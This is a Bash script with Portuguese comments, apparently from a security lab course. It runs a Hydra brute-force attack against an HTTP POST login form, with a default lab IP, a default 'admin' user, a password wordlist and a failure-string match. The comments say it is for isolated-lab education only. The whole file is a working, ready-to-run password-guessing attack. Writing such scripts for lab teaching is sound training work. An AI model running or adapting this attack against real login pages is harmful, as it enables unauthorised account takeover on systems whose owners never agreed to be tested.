#!/usr/bin/env bash
#
# http_bruteforce.sh
# -----------------------------------------------------------------------------
# Simulação de ataque de força bruta contra um FORMULÁRIO de login HTTP (POST)
# usando Hydra (http-post-form).
#
# Por que Hydra e não Medusa aqui?
#   O módulo `http` do Medusa (-m DIR:) testa autenticação HTTP Basic/Digest
#   protegida por diretório — NÃO formulários de login enviados por POST.
#   Para brute force de formulário web (campos usuário/senha via POST) a
#   ferramenta adequada é o Hydra com `http-post-form`. SSH e FTP continuam
#   com Medusa (ver os outros scripts).
#
# ⚠️  USO EXCLUSIVAMENTE EDUCACIONAL / LABORATÓRIO ISOLADO.
#     Nunca execute contra sistemas de terceiros sem autorização explícita.
#     Lei nº 12.737/2012 (Lei Carolina Dieckmann) e Marco Civil da Internet.
# -----------------------------------------------------------------------------
set -euo pipefail

# --- Parâmetros (ajuste conforme seu laboratório) ---------------------------
TARGET_IP="${1:-192.168.56.101}"            # IP da máquina-alvo (VM/container de lab)
USER="${2:-admin}"                           # Usuário a testar
WORDLIST="${3:-wordlist/passwords.txt}"      # Caminho da wordlist
LOGIN_PATH="${4:-/login.php}"                # Caminho do formulário de login
PORT="${5:-80}"                              # Porta do serviço HTTP
FAIL_STRING="${6:-incorret}"                 # Texto presente na resposta de FALHA

# --- Verificações básicas ---------------------------------------------------
if ! command -v hydra >/dev/null 2>&1; then
    echo "[!] Hydra não encontrado. Instale com: sudo apt install hydra -y"
    exit 1
fi

if [[ ! -f "${WORDLIST}" ]]; then
    echo "[!] Wordlist não encontrada: ${WORDLIST}"
    exit 1
fi

# --- Execução ----------------------------------------------------------------
echo "[*] Alvo .......: ${TARGET_IP}:${PORT}${LOGIN_PATH}"
echo "[*] Usuário ....: ${USER}"
echo "[*] Wordlist ...: ${WORDLIST}"
echo "[*] Protocolo ..: HTTP (formulário POST via Hydra)"
echo "[*] Falha se ...: resposta contém \"${FAIL_STRING}\""
echo "[*] Iniciando ataque de força bruta (ambiente de laboratório)..."
echo

# -l  usuário            -P  arquivo de senhas      -s  porta
# http-post-form "<path>:<corpo do POST>:<condição>"
#   ^USER^ / ^PASS^  são substituídos por Hydra a cada tentativa
#   F=<texto>        marca FALHA quando a resposta contém <texto>
# -t  tarefas paralelas  -f  para no primeiro par válido encontrado
hydra \
    -l "${USER}" \
    -P "${WORDLIST}" \
    -s "${PORT}" \
    "${TARGET_IP}" \
    http-post-form "${LOGIN_PATH}:user=^USER^&pass=^PASS^:F=${FAIL_STRING}" \
    -t 4 \
    -f

echo
echo "[*] Execução finalizada."
